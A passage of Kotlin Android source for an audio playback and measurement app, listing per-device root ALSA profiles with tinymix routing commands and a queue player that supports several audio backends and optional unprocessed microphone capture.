                            "/data/local/tmp/a2m_tinyalsa/tinymix -D 0 set 294 1",
                        routeDisableCommand =
                            "/data/local/tmp/a2m_tinyalsa/tinymix -D 0 set 294 0",
                        usesMmap = usesPixel10Mmap(Build.DEVICE, Build.VERSION.SDK_INT)
                    )
                }
                "lavender" -> when (requestedPcmDevice ?: 13) {
                    0 -> RootAlsaProfile(
                        label = "Redmi Note 7 lavender MultiMedia1",
                        expectedDevice = "lavender",
                        card = 0,
                        pcmDevice = 0,
                        pcmNode = "/dev/snd/pcmC0D0p",
                        periodSize = 1024,
                        periodCount = 4,
                        tinymixPath = "/data/local/tmp/a2m_tinyalsa_redmi/tinymix",
                        routeQueryCommand =
                            "/data/local/tmp/a2m_tinyalsa_redmi/tinymix -D 0 559",
                        routeEnableCommand =
                            "/data/local/tmp/a2m_tinyalsa_redmi/tinymix -D 0 559 1",
                        routeDisableCommand =
                            "/data/local/tmp/a2m_tinyalsa_redmi/tinymix -D 0 559 0"
                    )
                    1 -> RootAlsaProfile(
                        label = "Redmi Note 7 lavender MultiMedia2",
                        expectedDevice = "lavender",
                        card = 0,
                        pcmDevice = 1,
                        pcmNode = "/dev/snd/pcmC0D1p",
                        periodSize = 1024,
                        periodCount = 4,
                        tinymixPath = "/data/local/tmp/a2m_tinyalsa_redmi/tinymix",
                        routeQueryCommand =
                            "/data/local/tmp/a2m_tinyalsa_redmi/tinymix -D 0 560",
                        routeEnableCommand =
                            "/data/local/tmp/a2m_tinyalsa_redmi/tinymix -D 0 560 1",
                        routeDisableCommand =
                            "/data/local/tmp/a2m_tinyalsa_redmi/tinymix -D 0 560 0"
                    )
                    4 -> RootAlsaProfile(
                        label = "Redmi Note 7 lavender MultiMedia4 ULL",
                        expectedDevice = "lavender",
                        card = 0,
                        pcmDevice = 4,
                        pcmNode = "/dev/snd/pcmC0D4p",
                        periodSize = 1024,
                        periodCount = 4,
                        tinymixPath = "/data/local/tmp/a2m_tinyalsa_redmi/tinymix",
                        routeQueryCommand =
                            "/data/local/tmp/a2m_tinyalsa_redmi/tinymix -D 0 562",
                        routeEnableCommand =
                            "/data/local/tmp/a2m_tinyalsa_redmi/tinymix -D 0 562 1",
                        routeDisableCommand =
                            "/data/local/tmp/a2m_tinyalsa_redmi/tinymix -D 0 562 0"
                    )
                    13 -> RootAlsaProfile(
                        label = "Redmi Note 7 lavender MultiMedia5",
                        expectedDevice = "lavender",
                        card = 0,
                        pcmDevice = 13,
                        pcmNode = "/dev/snd/pcmC0D13p",
                        periodSize = 1024,
                        periodCount = 4,
                        tinymixPath = "/data/local/tmp/a2m_tinyalsa_redmi/tinymix",
                        routeQueryCommand =
                            "/data/local/tmp/a2m_tinyalsa_redmi/tinymix -D 0 563",
                        routeEnableCommand =
                            "/data/local/tmp/a2m_tinyalsa_redmi/tinymix -D 0 563 1",
                        routeDisableCommand =
                            "/data/local/tmp/a2m_tinyalsa_redmi/tinymix -D 0 563 0"
                    )
                    17 -> RootAlsaProfile(
                        label = "Redmi Note 7 lavender MultiMedia7 MM_NOIRQ",
                        expectedDevice = "lavender",
                        card = 0,
                        pcmDevice = 17,
                        pcmNode = "/dev/snd/pcmC0D17p",
                        periodSize = 240,
                        periodCount = 4,
                        tinymixPath = "/data/local/tmp/a2m_tinyalsa_redmi/tinymix",
                        routeQueryCommand =
                            "/data/local/tmp/a2m_tinyalsa_redmi/tinymix -D 0 565",
                        routeEnableCommand =
                            "/data/local/tmp/a2m_tinyalsa_redmi/tinymix -D 0 565 1",
                        routeDisableCommand =
                            "/data/local/tmp/a2m_tinyalsa_redmi/tinymix -D 0 565 0"
                    )
                    39 -> RootAlsaProfile(
                        label = "Redmi Note 7 lavender MultiMedia6",
                        expectedDevice = "lavender",
                        card = 0,
                        pcmDevice = 39,
                        pcmNode = "/dev/snd/pcmC0D39p",
                        periodSize = 1024,
                        periodCount = 4,
                        tinymixPath = "/data/local/tmp/a2m_tinyalsa_redmi/tinymix",
                        routeQueryCommand =
                            "/data/local/tmp/a2m_tinyalsa_redmi/tinymix -D 0 564",
                        routeEnableCommand =
                            "/data/local/tmp/a2m_tinyalsa_redmi/tinymix -D 0 564 1",
                        routeDisableCommand =
                            "/data/local/tmp/a2m_tinyalsa_redmi/tinymix -D 0 564 0"
                    )
                    else -> error(
                        "Redmi Note 7 direct ALSA supports PCM0, PCM1, PCM4, PCM13, PCM17, or PCM39"
                    )
                }
                "beyond1" -> when (requestedPcmDevice ?: 1) {
                    0 -> RootAlsaProfile(
                        label = "Galaxy S10 beyond1 RDMA0",
                        expectedDevice = "beyond1",
                        card = 0,
                        pcmDevice = 0,
                        pcmNode = "/dev/snd/pcmC0D0p",
                        periodSize = 192,
                        periodCount = 4,
                        tinymixPath = "/data/local/tmp/a2m_tinyalsa_s10/tinymix",
                        routeQueryCommand =
                            "/data/local/tmp/a2m_tinyalsa_s10/tinymix -D 0 get 1027 " +
                                "| grep -q '> On' && echo On || echo Off",
                        routeEnableCommand =
                            "/data/local/tmp/a2m_tinyalsa_s10/tinymix -D 0 set 1027 1",
                        routeDisableCommand =
                            "/data/local/tmp/a2m_tinyalsa_s10/tinymix -D 0 set 1027 0"
                    )
                    1 -> RootAlsaProfile(
                        label = "Galaxy S10 beyond1 RDMA1",
                        expectedDevice = "beyond1",
                        card = 0,
                        pcmDevice = 1,
                        pcmNode = "/dev/snd/pcmC0D1p",
                        periodSize = 192,
                        periodCount = 4,
                        tinymixPath = "/data/local/tmp/a2m_tinyalsa_s10/tinymix",
                        routeQueryCommand =
                            "/data/local/tmp/a2m_tinyalsa_s10/tinymix -D 0 get 1030 " +
                                "| grep -q '> On' && echo On || echo Off",
                        routeEnableCommand =
                            "/data/local/tmp/a2m_tinyalsa_s10/tinymix -D 0 set 1030 1",
                        routeDisableCommand =
                            "/data/local/tmp/a2m_tinyalsa_s10/tinymix -D 0 set 1030 0"
                    )
                    2 -> RootAlsaProfile(
                        label = "Galaxy S10 beyond1 RDMA2",
                        expectedDevice = "beyond1",
                        card = 0,
                        pcmDevice = 2,
                        pcmNode = "/dev/snd/pcmC0D2p",
                        periodSize = 192,
                        periodCount = 4,
                        tinymixPath = "/data/local/tmp/a2m_tinyalsa_s10/tinymix",
                        routeQueryCommand =
                            "/data/local/tmp/a2m_tinyalsa_s10/tinymix -D 0 get 1033 " +
                                "| grep -q '> On' && echo On || echo Off",
                        routeEnableCommand =
                            "/data/local/tmp/a2m_tinyalsa_s10/tinymix -D 0 set 1033 1",
                        routeDisableCommand =
                            "/data/local/tmp/a2m_tinyalsa_s10/tinymix -D 0 set 1033 0"
                    )
                    101 -> RootAlsaProfile(
                        label = "Galaxy S10 beyond1 RDMA1 post-route DV829 AG17",
                        expectedDevice = "beyond1",
                        card = 0,
                        pcmDevice = 1,
                        pcmNode = "/dev/snd/pcmC0D1p",
                        periodSize = 192,
                        periodCount = 4,
                        tinymixPath = "/data/local/tmp/a2m_tinyalsa_s10/tinymix",
                        routeQueryCommand =
                            "/data/local/tmp/a2m_tinyalsa_s10/tinymix -D 0 get 1030 " +
                                "| grep -q '> On' && echo On || echo Off",
                        routeEnableCommand =
                            "/data/local/tmp/a2m_tinyalsa_s10/tinymix -D 0 set 1030 1 && " +
                                "/data/local/tmp/a2m_tinyalsa_s10/tinymix -D 0 set 626 829 && " +
                                "/data/local/tmp/a2m_tinyalsa_s10/tinymix -D 0 set 646 829 && " +
                                "/data/local/tmp/a2m_tinyalsa_s10/tinymix -D 0 set 628 17 && " +
                                "/data/local/tmp/a2m_tinyalsa_s10/tinymix -D 0 set 648 17",
                        routeDisableCommand =
                            "/data/local/tmp/a2m_tinyalsa_s10/tinymix -D 0 set 1030 0; " +
                                "/data/local/tmp/a2m_tinyalsa_s10/tinymix -D 0 set 626 817; " +
                                "/data/local/tmp/a2m_tinyalsa_s10/tinymix -D 0 set 646 817; " +
                                "/data/local/tmp/a2m_tinyalsa_s10/tinymix -D 0 set 628 17; " +
                                "/data/local/tmp/a2m_tinyalsa_s10/tinymix -D 0 set 648 17"
                    )
                    102 -> RootAlsaProfile(
                        label = "Galaxy S10 beyond1 RDMA1 post-route DV821 AG17",
                        expectedDevice = "beyond1",
                        card = 0,
                        pcmDevice = 1,
                        pcmNode = "/dev/snd/pcmC0D1p",
                        periodSize = 192,
                        periodCount = 4,
                        tinymixPath = "/data/local/tmp/a2m_tinyalsa_s10/tinymix",
                        routeQueryCommand =
                            "/data/local/tmp/a2m_tinyalsa_s10/tinymix -D 0 get 1030 " +
                                "| grep -q '> On' && echo On || echo Off",
                        routeEnableCommand =
                            "/data/local/tmp/a2m_tinyalsa_s10/tinymix -D 0 set 1030 1 && " +
                                "/data/local/tmp/a2m_tinyalsa_s10/tinymix -D 0 set 626 821 && " +
                                "/data/local/tmp/a2m_tinyalsa_s10/tinymix -D 0 set 646 821 && " +
                                "/data/local/tmp/a2m_tinyalsa_s10/tinymix -D 0 set 628 17 && " +
                                "/data/local/tmp/a2m_tinyalsa_s10/tinymix -D 0 set 648 17",
                        routeDisableCommand =
                            "/data/local/tmp/a2m_tinyalsa_s10/tinymix -D 0 set 1030 0; " +
                                "/data/local/tmp/a2m_tinyalsa_s10/tinymix -D 0 set 626 817; " +
                                "/data/local/tmp/a2m_tinyalsa_s10/tinymix -D 0 set 646 817; " +
                                "/data/local/tmp/a2m_tinyalsa_s10/tinymix -D 0 set 628 17; " +
                                "/data/local/tmp/a2m_tinyalsa_s10/tinymix -D 0 set 648 17"
                    )
                    else -> error(
                        "Galaxy S10 direct ALSA supports PCM0, PCM1, PCM2, or profiles 101/102"
                    )
                }
                "b2q" -> when (requestedPcmDevice ?: 9) {
                    0 -> RootAlsaProfile(
                        label = "ZFlip3 b2q MultiMedia1",
                        expectedDevice = "b2q",
                        card = 0,
                        pcmDevice = 0,
                        pcmNode = "/dev/snd/pcmC0D0p",
                        periodSize = 192,
                        periodCount = 4,
                        tinymixPath = "/data/local/tmp/a2m_tinyalsa_postroot/tinymix",
                        routeQueryCommand =
                            "/data/local/tmp/a2m_tinyalsa_postroot/tinymix -D 0 get 2430",
                        routeEnableCommand =
                            "/data/local/tmp/a2m_tinyalsa_postroot/tinymix -D 0 set 2430 1 0",
                        routeDisableCommand =
                            "/data/local/tmp/a2m_tinyalsa_postroot/tinymix -D 0 set 2430 0 0"
                    )
                    9 -> RootAlsaProfile(
                        label = "ZFlip3 b2q MultiMedia5",
                        expectedDevice = "b2q",
                        card = 0,
                        pcmDevice = 9,
                        pcmNode = "/dev/snd/pcmC0D9p",
                        periodSize = 256,
                        periodCount = 4,
                        tinymixPath = "/data/local/tmp/a2m_tinyalsa_postroot/tinymix",
                        routeQueryCommand =
                            "/data/local/tmp/a2m_tinyalsa_postroot/tinymix -D 0 get 2434",
                        routeEnableCommand =
                            "/data/local/tmp/a2m_tinyalsa_postroot/tinymix -D 0 set 2434 1 0",
                        routeDisableCommand =
                            "/data/local/tmp/a2m_tinyalsa_postroot/tinymix -D 0 set 2434 0 0"
                    )
                    else -> error(
                        "ZFlip3 direct ALSA experimental PCM must be 0 or 9: " +
                            requestedPcmDevice
                    )
                }
                else -> error(
                    "Direct ALSA supports only the verified profiles for Pixel 4(flame), Pixel 7(panther), " +
                        "Pixel 10(frankel), " +
                        "Redmi Note 7(lavender), Galaxy S10(beyond1), " +
                        "ZFlip3(b2q), and ROG5s(ASUS_I005_1): " +
                        "${Build.MODEL}/${Build.DEVICE}"
                )
            }
        }
    }
}

private fun shellQuote(value: String): String {
    return "'" + value.replace("'", "'\"'\"'") + "'"
}

private class AudioQueuePlayer(
    private val context: Context,
    private val onStateChanged: (PlaybackUiState) -> Unit,
    private val onPathStatusChanged: (String) -> Unit,
    private val onRecordingStateChanged: (RecordingUiState) -> Unit,
    private val onError: (String) -> Unit
) {
    private val handler = Handler(Looper.getMainLooper())
    private val playbackScope = CoroutineScope(SupervisorJob() + Dispatchers.IO)
    private val playbackMutex = Mutex()
    private var playbackJob: Job? = null
    private var lastPlaybackJob: Job? = null
    fun playbackGeneration(): Int = playbackRunId
    fun isPlaybackSettled(): Boolean = playbackJob?.isCompleted != false && lastPlaybackJob?.isCompleted != false && currentRootAlsaCleanupThread?.isAlive != true

    @Volatile
    private var stopped = true

    @Volatile
    private var currentTrack: AudioTrack? = null
    private var activeProcessing = PlaybackProcessing()
    private var activeRouting: PlaybackRouting? = null

    @Volatile
    private var currentMediaPlayer: MediaPlayer? = null

    @Volatile
    private var currentAaudioStream: NativeAaudioStream? = null

    @Volatile
    private var currentRootAlsaProcess: Process? = null

    @Volatile
    private var currentRouteAssistTrack: AudioTrack? = null

    @Volatile
    private var currentRouteAssistThread: Thread? = null

    @Volatile
    private var currentRootAlsaProfile: RootAlsaProfile? = null

    @Volatile
    private var currentRootAlsaCleanupThread: Thread? = null

    @Volatile
    private var currentMicRecorder: MicrophoneRecorder? = null
    private var activePhysicalSpeaker: PhysicalSpeakerSession? = null

    @Volatile
    private var initHijackShell: InitHijackSession? = null

    private val initHijackShellLock = Any()

    @Volatile
    private var playbackRunId = 0

    fun play(request: QueuePlaybackRequest) {
        play(
            items = request.items,
            sameFileDelayMillis = request.sameFileDelayMillis,
            differentFileDelayMillis = request.differentFileDelayMillis,
            useAaudioExclusive = request.useAaudioExclusive,
            useDirectAlsa = request.useDirectAlsa,
            useDirectAlsaInitHijack = request.useDirectAlsaInitHijack,
            useLowLatencyAudioTrack = request.useLowLatencyAudioTrack,
            forceStereoRouteAssist = request.forceStereoRouteAssist,
            directAlsaPcmDevice = request.directAlsaPcmDevice,
            recordUnprocessed = request.recordUnprocessed,
            processing = request.processing
        )
    }

    fun play(
        items: List<QueueItem>,
        sameFileDelayMillis: Long,
        differentFileDelayMillis: Long,
        useAaudioExclusive: Boolean,
        useDirectAlsa: Boolean,
        useDirectAlsaInitHijack: Boolean,
        useLowLatencyAudioTrack: Boolean,
        forceStereoRouteAssist: Boolean,
        directAlsaPcmDevice: Int?,
        recordUnprocessed: Boolean,
        processing: PlaybackProcessing
    ) {
        val previousJob = playbackJob
        stop()
        if (items.isEmpty()) return

        val previousCleanupThread = currentRootAlsaCleanupThread

        val runId = playbackRunId + 1
        playbackRunId = runId
        val first = items.first()
        postState(PlaybackUiState.Playing(first.sourceUri, first.displayName, 1, first.repeatCount), runId)
        playbackJob = playbackScope.launch {
            playbackMutex.withLock {
                // Release previous streams and route cleanup before starting the next run.
                previousJob?.join()
                previousCleanupThread?.join()
                if (!isActive || runId != playbackRunId) return@launch
                stopped = false
                playQueue(
                    runId = runId,
                    items = items,
                    sameFileDelayMillis = sameFileDelayMillis,
                    differentFileDelayMillis = differentFileDelayMillis,
                    useAaudioExclusive = useAaudioExclusive,
                    useDirectAlsa = useDirectAlsa,
                    useDirectAlsaInitHijack = useDirectAlsaInitHijack,
                    useLowLatencyAudioTrack = useLowLatencyAudioTrack,
                    forceStereoRouteAssist = forceStereoRouteAssist,
                    directAlsaPcmDevice = directAlsaPcmDevice,
                    recordUnprocessed = recordUnprocessed,
                    processing = processing
                )
            }
        }
    }

    fun stop() {
        if (playbackJob != null) lastPlaybackJob = playbackJob
        stopped = true
        playbackJob?.cancel()
        playbackJob = null
        currentMicRecorder?.requestStop()
        stopCurrentTrack()
        postState(PlaybackUiState.Idle, runId = null)
    }

    fun release() {
        stop()
        initHijackShell?.close()
        initHijackShell = null
        playbackScope.cancel()
    }

    private fun playQueue(
        runId: Int,
        items: List<QueueItem>,
        sameFileDelayMillis: Long,
        differentFileDelayMillis: Long,
        useAaudioExclusive: Boolean,
        useDirectAlsa: Boolean,
        useDirectAlsaInitHijack: Boolean,
        useLowLatencyAudioTrack: Boolean,
        forceStereoRouteAssist: Boolean,
        directAlsaPcmDevice: Int?,
        recordUnprocessed: Boolean,
        processing: PlaybackProcessing
    ) {
        val requestedPath = when {
            useDirectAlsaInitHijack -> "Direct ALSA init-hijack"
            useDirectAlsa -> "Direct ALSA"
            useAaudioExclusive -> "AAudio EXCLUSIVE"
            useLowLatencyAudioTrack -> "AudioTrack LOW_LATENCY"
            else -> "AudioTrack"
        }
        Log.i(
            LOG_TAG,
            "playQueue start items=${items.size} sameDelay=$sameFileDelayMillis " +
                "diffDelay=$differentFileDelayMillis requestedPath=$requestedPath " +
                "recordUnprocessed=$recordUnprocessed"
        )
        var sessionRecorder: MicrophoneRecorder? = null
        try {
            val backend = PlaybackBackend.fromLegacy(useDirectAlsa, useDirectAlsaInitHijack, useAaudioExclusive)
            processing.validateFor(backend)
            if (useDirectAlsa) check(hasRootAccess()) { "Grant root access to the app to use ALSA(root)." }
            if (useDirectAlsaInitHijack) check(deviceSupportsInitAlsa()) { "ALSA(init) does not support this device and build." }
            activeProcessing = processing
            if (processing.audioIo.speaker != PhysicalSide.DEFAULT) {
                activePhysicalSpeaker = PhysicalSpeakerSession(processing.audioIo.speaker)
            }
            Log.i(LOG_TAG, "A2M_PLAYBACK_SETTINGS backend=${backend.name} processing=${debugProcessingJson(processing)}")
            if (backend == PlaybackBackend.AUDIO_TRACK) {
                activeRouting = PlaybackRouting(context, processing.location).also { it.apply() }
            }
            if (stopped) return
            if (recordUnprocessed) {
                val recorder = createMicrophoneRecorder(context, processing.audioIo)
                recorder.start()
                sessionRecorder = recorder
                currentMicRecorder = recorder
                Log.i(
                    LOG_TAG,
                    "micRecording start requestedSource=${recorder.requestedSourceLabel} " +
                        "actualSource=${recorder.actualAudioSource} " +
                        "platformSupport=${recorder.platformReportsUnprocessedSupport} " +
                        "sampleRate=${recorder.sampleRate} channels=${recorder.channelCount} " +
                        "file=${recorder.outputFile.absolutePath}"
                )
                postRecordingState(
                    RecordingUiState.Recording(
                        filePath = recorder.outputFile.absolutePath,
                        platformReportsUnprocessedSupport =
                            recorder.platformReportsUnprocessedSupport
                    ),
                    runId
                )
            } else {
                postRecordingState(RecordingUiState.Idle, runId)
            }
            activePhysicalSpeaker?.takeUnless { it.applyAfterRouteAssist }?.apply()
            if (useDirectAlsaInitHijack) {
                playInitHijackQueue(
                    runId = runId,
                    items = items,
                    sameFileDelayMillis = sameFileDelayMillis,
                    differentFileDelayMillis = differentFileDelayMillis
                )
                return
            }
            items.forEachIndexed { itemIndex, item ->
                if (stopped) return

                val wavSpec = try {
                    parseWavPcmFile(File(item.localPath))
                } catch (exception: Exception) {
                    if (useAaudioExclusive || useDirectAlsa) {
                        throw IllegalArgumentException(
                            "$requestedPath supports only PCM WAV files: ${item.displayName}",
                            exception
                        )
                    }
                    Log.w(
                        LOG_TAG,
                        "PCM parse failed for ${item.displayName}; falling back to MediaPlayer",
                        exception
                    )
                    null
                }

                if (wavSpec != null) {
                    Log.i(
                        LOG_TAG,
                        "PCM ready file=${item.displayName} sampleRate=${wavSpec.sampleRate} " +
                            "encoding=${wavSpec.encoding} bits=${wavSpec.bitsPerSample} " +
                            "frameSize=${wavSpec.frameSize} dataSize=${wavSpec.dataSize}"
                    )
                }

                if (useDirectAlsa) {
                    val spec = checkNotNull(wavSpec)
                    playPcmRepeatsWithRootAlsa(
                        runId = runId,
                        item = item,
                        wavSpec = spec,
                        sameFileDelayMillis = sameFileDelayMillis,
                        forceStereoRouteAssist = forceStereoRouteAssist,
                        directAlsaPcmDevice = directAlsaPcmDevice
                    )
                } else if (useAaudioExclusive) {
                    val spec = checkNotNull(wavSpec)
                    playPcmRepeatsWithAaudio(
                        runId = runId,
                        item = item,
                        wavSpec = spec,
                        sameFileDelayMillis = sameFileDelayMillis
                    )
                } else {
                    val playedWithPcm = wavSpec?.let { spec ->
                        runCatching {
                            playPcmRepeats(
                                runId = runId,
                                item = item,
                                wavSpec = spec,
                                sameFileDelayMillis = sameFileDelayMillis,
                                useLowLatency = useLowLatencyAudioTrack
                            )
                        }.onFailure { exception ->
                            // Do not turn an effect/routing failure into unprocessed playback or replay a partial signal.
                            if (activeProcessing != PlaybackProcessing()) throw exception
                            if (!stopped) {
                                Log.w(
                                    LOG_TAG,
                                    "PCM stream path failed for ${item.displayName}; falling back to MediaPlayer",
                                    exception
                                )
                            }
                        }.isSuccess
                    } ?: false

                    if (!playedWithPcm && !stopped) {
                        playMediaPlayerRepeats(
                            runId = runId,
                            item = item,
                            sameFileDelayMillis = sameFileDelayMillis
                        )
                    }
                }

                if (!stopped && itemIndex < items.lastIndex) {
                    waitBeforeNext(
                        runId = runId,
                        delayMillis = differentFileDelayMillis,
                        nextItem = items[itemIndex + 1],
                        nextRepeat = 1
                    )
                }
            }
        } catch (exception: Throwable) {
            if (!stopped) {
                Log.e(LOG_TAG, "$requestedPath playback failed", exception)
                postError(
                    "$requestedPath playback failed: ${exception.message ?: exception.javaClass.simpleName}",
                    runId
                )
            }
            if (recordUnprocessed && sessionRecorder == null) {
                postRecordingState(
                    RecordingUiState.Failed(
                        exception.message ?: exception.javaClass.simpleName
                    ),
                    runId
                )
            }
        } finally {
            sessionRecorder?.let { recorder ->
                if (currentMicRecorder === recorder) currentMicRecorder = null
                runCatching { recorder.finish() }
                    .onSuccess { result ->
                        Log.i(
                            LOG_TAG,
                            "micRecording complete requestedSource=${recorder.requestedSourceLabel} " +
                                "actualSource=${result.audioSource} " +
                                "platformSupport=${result.platformReportsUnprocessedSupport} " +
                                "sampleRate=${result.sampleRate} channels=${result.channelCount} " +
                                "dataBytes=${result.dataBytes} durationMs=${result.durationMillis} " +
                                "file=${result.file.absolutePath}"
                        )
                        val proof = JSONObject().put("backend",result.backend).put("side",result.physicalSide)
                            .put("microphone_id",result.microphoneId).put("capture_channels",result.captureChannels)
                            .put("selected_channel",result.selectedChannel).put("sample_rate",result.sampleRate)
                            .put("speaker",processing.audioIo.speaker.name).put("file",result.file.absolutePath)
                            .put("restored",true).put("profile_id",physicalAudioProfile()?.id ?: JSONObject.NULL)
                            .put("mapping_evidence",result.mappingEvidence)
                            .put("selected_channels",org.json.JSONArray(result.selectedChannels))
                            .put("microphone_ids",org.json.JSONArray(result.microphoneIds))
                            .put("output_channels",result.channelCount)
                        File(result.file.path+".capture.json").writeText(proof.toString(2))
                        Log.i(LOG_TAG,"A2M_MIC_CAPTURE " + proof.toString())
                        postRecordingState(
                            RecordingUiState.Completed(
                                filePath = result.file.absolutePath,
                                dataBytes = result.dataBytes,
                                durationMillis = result.durationMillis,
                                platformReportsUnprocessedSupport =
                                    result.platformReportsUnprocessedSupport
                            ),
                            runId
                        )
                    }
                    .onFailure { exception ->
                        Log.e(LOG_TAG, "UNPROCESSED microphone finalization failed", exception)
                        postRecordingState(
                            RecordingUiState.Failed(
                                exception.message ?: exception.javaClass.simpleName
                            ),
                            runId
                        )
                    }
            }
            activeRouting?.close()
            activeRouting = null
            runCatching { activePhysicalSpeaker?.close()
                if(activePhysicalSpeaker != null) Log.i(LOG_TAG,"A2M_PHYSICAL_SPEAKER_RESTORED true")
            }.onFailure { exception ->
                Log.e(LOG_TAG,"Physical speaker restoration failed",exception)
                postError("Physical speaker restoration failed: ${exception.message}",runId)
            }
            activePhysicalSpeaker = null
            activeProcessing = PlaybackProcessing()
            Log.i(LOG_TAG, "playQueue finish stopped=$stopped")
            stopped = true
            postState(PlaybackUiState.Idle, runId = runId)
        }
    }

    private fun playRepeatWithRetries(
        runId: Int,
        item: QueueItem,
        currentRepeat: Int
    ): Boolean {
        var retryCount = 0
        while (!stopped) {
            Log.i(LOG_TAG, "playRepeat start file=${item.displayName} repeat=$currentRepeat/${item.repeatCount}")
            postState(
                PlaybackUiState.Playing(
                    currentUri = item.sourceUri,
                    currentDisplayName = item.displayName,
                    currentRepeat = currentRepeat,
                    totalRepeats = item.repeatCount
                ),
                runId = runId
            )

            val result = runCatching {
                playWithMediaPlayerOnce(item)
            }

            if (result.isSuccess) return true
            if (stopped) return false

            Log.e(LOG_TAG, "playRepeat failed file=${item.displayName} repeat=$currentRepeat", result.exceptionOrNull())

            if (retryCount >= MAX_PLAYBACK_RETRIES) {
                postError("${item.displayName}: repeat $currentRepeat failed. Skipping to the next file.", runId)
                return false
            }

            retryCount += 1
            postError("${item.displayName}: repeat $currentRepeat failed. Retrying (${retryCount}/${MAX_PLAYBACK_RETRIES}).", runId)
            waitBeforeNext(
                runId = runId,
                delayMillis = RETRY_DELAY_MILLIS,
                nextItem = item,
                nextRepeat = currentRepeat
            )
        }
        return false
    }

    private fun playMediaPlayerRepeats(
        runId: Int,
        item: QueueItem,
        sameFileDelayMillis: Long
    ) {
        var repeat = 0
        while (repeat < item.repeatCount && !stopped) {
            val currentRepeat = repeat + 1
            val played = playRepeatWithRetries(
                runId = runId,
                item = item,
                currentRepeat = currentRepeat
            )
            if (!played) break

            repeat += 1
            if (repeat < item.repeatCount) {
                waitBeforeNext(
                    runId = runId,
                    delayMillis = sameFileDelayMillis,
                    nextItem = item,
                    nextRepeat = repeat + 1
                )
            }
        }
    }

    private fun playPcmRepeats(
        runId: Int,
        item: QueueItem,
        wavSpec: WavPcmSpec,
        sameFileDelayMillis: Long,
        useLowLatency: Boolean
    ) {
        val audioTrack = createPcm16AudioTrack(wavSpec, useLowLatency)
        currentTrack = audioTrack
        var effect: AttachedPlaybackEffect? = null
        try {
            effect = AttachedPlaybackEffect.attach(audioTrack.audioSessionId, wavSpec.channelCount,
                wavSpec.sampleRate, activeProcessing.effects)
            val pathLabel = if (useLowLatency) "AudioTrack LOW_LATENCY" else "AudioTrack"
            postPathStatus("Actual: $pathLabel", runId)
            Log.i(
                LOG_TAG,
                "$pathLabel stream start file=${item.displayName} repeats=${item.repeatCount} " +
                    "state=${audioTrack.state} performanceMode=${audioTrack.performanceMode}"
            )
            audioTrack.play()

            var framesWritten = 0L
            var routeVerified = false
            repeat(item.repeatCount) { repeatIndex ->
                if (stopped) return@repeat

                val currentRepeat = repeatIndex + 1
                Log.i(LOG_TAG, "PCM repeat queue file=${item.displayName} repeat=$currentRepeat/${item.repeatCount}")
                postState(
                    PlaybackUiState.Playing(
                        currentUri = item.sourceUri,
                        currentDisplayName = item.displayName,
                        currentRepeat = currentRepeat,
                        totalRepeats = item.repeatCount
                    ),
                    runId = runId
                )

                framesWritten += writePcm16AudioData(File(item.localPath), wavSpec) { buffer, byteCount ->
                    writeFully(audioTrack, buffer, byteCount)
                    if (!routeVerified && !stopped) {
                        val route = activeRouting?.verify({ audioTrack.routedDevice }, { stopped })
                        postPathStatus("Actual: $pathLabel · $route · Effect: ${activeProcessing.effects.selection.label}", runId)
                        routeVerified = true
                    }
                }

                if (!stopped && currentRepeat < item.repeatCount && sameFileDelayMillis > 0L) {
                    postState(
                        PlaybackUiState.Waiting(
                            currentUri = item.sourceUri,
                            currentDisplayName = item.displayName,
                            nextRepeat = currentRepeat + 1,
                            totalRepeats = item.repeatCount
                        ),
                        runId = runId
                    )
                    framesWritten += writePcm16Silence(wavSpec, sameFileDelayMillis) { buffer, byteCount ->
                        writeFully(audioTrack, buffer, byteCount)
                    }
                }
            }

            if (!stopped) {
                waitForAudioTrackDrain(audioTrack, framesWritten, wavSpec.sampleRate)
                Log.i(LOG_TAG, "AudioTrack stream complete file=${item.displayName} framesWritten=$framesWritten")
            }
        } finally {
            effect?.close()
            if (currentTrack === audioTrack) {
                currentTrack = null
            }
            releaseAudioTrack(audioTrack)
        }
    }

    private fun playPcmRepeatsWithAaudio(
        runId: Int,
        item: QueueItem,
        wavSpec: WavPcmSpec,
        sameFileDelayMillis: Long
    ) {
        val stream = NativeAaudioStream.open(
            sampleRate = wavSpec.sampleRate,
            channelCount = wavSpec.channelCount
        )
        currentAaudioStream = stream
        val info = stream.info
        Log.i(LOG_TAG, "AAudio stream start file=${item.displayName} repeats=${item.repeatCount}")

        try {
            postPathStatus(
                "Actual: AAudio EXCLUSIVE / LOW_LATENCY / ${info.sampleRate} Hz / burst ${info.framesPerBurst}",
                runId
            )
            Log.i(
                LOG_TAG,
                "AAudio stream opened requestedSharing=EXCLUSIVE actualSharing=${info.sharingModeLabel} " +
                    "performance=${info.performanceModeLabel} sampleRate=${info.sampleRate} " +
                    "channels=${info.channelCount} framesPerBurst=${info.framesPerBurst} " +
                    "bufferCapacity=${info.bufferCapacityFrames} bufferSize=${info.bufferSizeFrames}"
            )

            var streamStarted = false
            fun writeToAaudio(buffer: ByteArray, byteCount: Int) {
                if (!streamStarted) {
                    val primedBytes = stream.write(
                        buffer = buffer,
                        offset = 0,
                        byteCount = byteCount,
                        timeoutNanos = AAUDIO_NON_BLOCKING_TIMEOUT_NANOS
                    )
                    if (primedBytes <= 0) {
                        error("AAudio buffer prefill failed: $primedBytes")
                    }
                    stream.start()
                    streamStarted = true
                    Log.i(LOG_TAG, "AAudio stream started prefilledBytes=$primedBytes")
                    if (primedBytes < byteCount) {
                        writeFully(
                            stream = stream,
                            buffer = buffer,
                            byteCount = byteCount,
                            initialOffset = primedBytes
                        )
                    }
                } else {
                    writeFully(stream, buffer, byteCount)
                }
            }

            var framesWritten = 0L
            repeat(item.repeatCount) { repeatIndex ->
                if (stopped) return@repeat

                val currentRepeat = repeatIndex + 1
                Log.i(
                    LOG_TAG,
                    "AAudio repeat queue file=${item.displayName} repeat=$currentRepeat/${item.repeatCount}"
                )
                postState(
                    PlaybackUiState.Playing(
                        currentUri = item.sourceUri,
                        currentDisplayName = item.displayName,
                        currentRepeat = currentRepeat,
                        totalRepeats = item.repeatCount
                    ),
                    runId = runId
                )

                framesWritten += writePcm16AudioData(File(item.localPath), wavSpec) { buffer, byteCount ->
                    writeToAaudio(buffer, byteCount)
                }

                if (!stopped && currentRepeat < item.repeatCount && sameFileDelayMillis > 0L) {
                    postState(
                        PlaybackUiState.Waiting(
                            currentUri = item.sourceUri,
                            currentDisplayName = item.displayName,
                            nextRepeat = currentRepeat + 1,
                            totalRepeats = item.repeatCount
                        ),
                        runId = runId
                    )
